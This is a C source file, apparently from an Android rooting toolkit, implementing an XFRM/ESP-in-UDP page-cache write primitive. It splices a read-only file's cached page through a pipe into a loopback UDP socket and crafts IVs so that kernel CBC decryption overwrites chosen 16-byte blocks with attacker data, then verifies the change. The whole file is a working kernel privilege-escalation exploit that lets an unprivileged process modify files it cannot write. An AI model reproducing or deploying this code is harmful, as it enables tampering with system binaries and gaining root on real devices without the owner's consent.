// SPDX-License-Identifier: GPL-2.0-only
// Adapted from DFRoot (diabl0w/DFRoot, GPL-2.0) and DirtyWrap-Android/DWRoot
// (GPL-2.0). See THIRD_PARTY_NOTICES.md.
#define _GNU_SOURCE
#include "xfrm_page_cache_writer.h"

#include "aes256.h"

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <stdio.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <unistd.h>

void xfrm_page_cache_writer_init(struct xfrm_page_cache_writer *writer,
                                 int encap_port, int sender_port,
                                 uint32_t spi, const uint8_t aes_key[32]) {
    memset(writer, 0, sizeof(*writer));
    writer->encap_port = encap_port;
    writer->sender_port = sender_port;
    writer->spi = spi;
    writer->seq = 1;
    memcpy(writer->aes_key, aes_key, sizeof(writer->aes_key));
}

/* IV = AES256_ECB_DEC(key, old_content) XOR desired
 * kernel CBC-decrypt: pt = AES_DEC(key, ct) XOR IV = AES_DEC(key, old) XOR IV = desired */
static void compute_iv(const struct xfrm_page_cache_writer *writer,
                       const uint8_t old_content[16],
                       const uint8_t desired[16], uint8_t iv[16]) {
    uint8_t dec[16];
    aes256_ecb_decrypt(writer->aes_key, old_content, dec);
    for (int i = 0; i < 16; i++) iv[i] = dec[i] ^ desired[i];
}

int xfrm_page_cache_write(struct xfrm_page_cache_writer *writer,
                          const char *path, const uint8_t *payload,
                          size_t len, size_t foff) {
    if (!writer || !path || !payload || len == 0 || len % 16 != 0) {
        printf("patch_file_cbc: bad len %zu\n", len);
        return -1;
    }
    int sk = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk < 0) {
        printf("socket: %s\n", strerror(errno));
        return -1;
    }
    int opt = 1;
    setsockopt(sk, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port = htons((uint16_t)writer->sender_port),
        .sin_addr = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (bind(sk, (struct sockaddr *)&src, sizeof(src)) < 0)
        printf("bind sender port %d: %s\n", writer->sender_port, strerror(errno));
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port = htons((uint16_t)writer->encap_port),
        .sin_addr = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (connect(sk, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect encap port %d: %s\n", writer->encap_port, strerror(errno));
        close(sk);
        return -1;
    }
    int file_fd = open(path, O_RDONLY);
    if (file_fd < 0) {
        printf("open %s: %s\n", path, strerror(errno));
        close(sk);
        return -1;
    }
    int pfd[2];
    if (pipe(pfd) < 0) {
        printf("pipe: %s\n", strerror(errno));
        close(file_fd);
        close(sk);
        return -1;
    }

    int rc = 0;
    size_t blocks = len / 16;
    for (size_t i = 0; i < blocks; i++) {
        off_t off = (off_t)(foff + i * 16);
        int ok = 0;
        for (int attempt = 0; attempt < 4 && !ok; attempt++) {
            uint8_t oldc[16] = {0};
            if (pread(file_fd, oldc, 16, off) != 16) {
                printf("pread 0x%lx: %s\n", (long)off, strerror(errno));
                rc = -1;
                goto out;
            }
            uint8_t desired[16];
            memcpy(desired, payload + i * 16, 16);
            if (memcmp(oldc, desired, 16) == 0) {
                ok = 1;
                break;
            }
            uint8_t iv[16];
            compute_iv(writer, oldc, desired, iv);

            uint8_t hdr[24];
            uint32_t spi_be = htonl(writer->spi);
            uint32_t seq_be = htonl(writer->seq++);
            memcpy(hdr + 0, &spi_be, 4);
            memcpy(hdr + 4, &seq_be, 4);
            memcpy(hdr + 8, iv, 16);

            struct iovec iov = { .iov_base = hdr, .iov_len = 24 };
            if (vmsplice(pfd[1], &iov, 1, SPLICE_F_GIFT) != 24) {
                printf("vmsplice hdr: %s\n", strerror(errno));
                continue;
            }
            off_t foff2 = off;
            if (splice(file_fd, &foff2, pfd[1], NULL, 16, SPLICE_F_MOVE) != 16) {
                printf("splice file: %s\n", strerror(errno));
                continue;
            }
            ssize_t s = splice(pfd[0], NULL, sk, NULL, 40, 0);
            if (s != 40) {
                printf("splice pipe->udp: %zd/40 errno=%s\n", s, strerror(errno));
                continue;
            }
            uint8_t chk[16];
            if (pread(file_fd, chk, 16, off) == 16 &&
                memcmp(chk, desired, 16) == 0)
                ok = 1;
            else
                printf("block 0x%lx verify miss (attempt %d)\n",
                       (long)off, attempt + 1);
        }
        if (!ok) {
            printf("patch failed at 0x%lx (block %zu/%zu)\n",
                   (long)off, i, blocks);
            rc = -1;
            goto out;
        }
    }
    printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
out:
    close(pfd[0]);
    close(pfd[1]);
    close(file_fd);
    close(sk);
    return rc;
}
